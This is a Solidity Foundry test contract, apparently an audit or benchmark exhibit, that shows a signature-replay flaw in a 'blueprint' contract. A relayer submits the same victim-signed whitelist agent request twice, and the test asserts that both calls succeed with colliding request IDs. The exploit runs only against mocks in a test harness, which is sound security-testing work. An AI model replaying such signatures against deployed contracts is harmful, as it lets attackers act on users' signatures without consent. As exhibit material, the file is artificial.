// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_185_L11_r1 is ExhibitHarness {
    function _setupWhitelist(address signer, uint256 tokenId) private {
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(signer, tokenId);
        blueprint.addWhitelistAddress(signer);
    }

    function _sign(uint256 pk, bytes32 pid, string memory prop, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function _attack(address relayer, uint256 pk, address signer) private {
        bytes32 pid = keccak256("whitelist-collision");
        string memory prop = "base64Proposal";
        string memory url = "app.crestal.network";
        bytes memory sig = _sign(pk, pid, prop, url);

        vm.prank(relayer);
        bytes32 req1 = blueprint.createAgentWithWhitelistUsersWithSig(pid, prop, address(0), url, 1, sig);

        bool ok2;
        bytes32 req2;
        vm.prank(relayer);
        try blueprint.createAgentWithWhitelistUsersWithSig(pid, prop, address(0), url, 1, sig) returns (bytes32 r) {
            ok2 = true;
            req2 = r;
        } catch {}

        assertTrue(ok2, "second identical whitelist request did not succeed");
        assertEq(req1, req2, "requestID collision did not occur");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_specific_timing", 1);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        address relayer = address(0xBEEF);

        _victim(signer);
        _attacker(relayer);
        _protocol(address(blueprint));

        _setupWhitelist(signer, 1);
        _attack(relayer, pk, signer);
    }
}
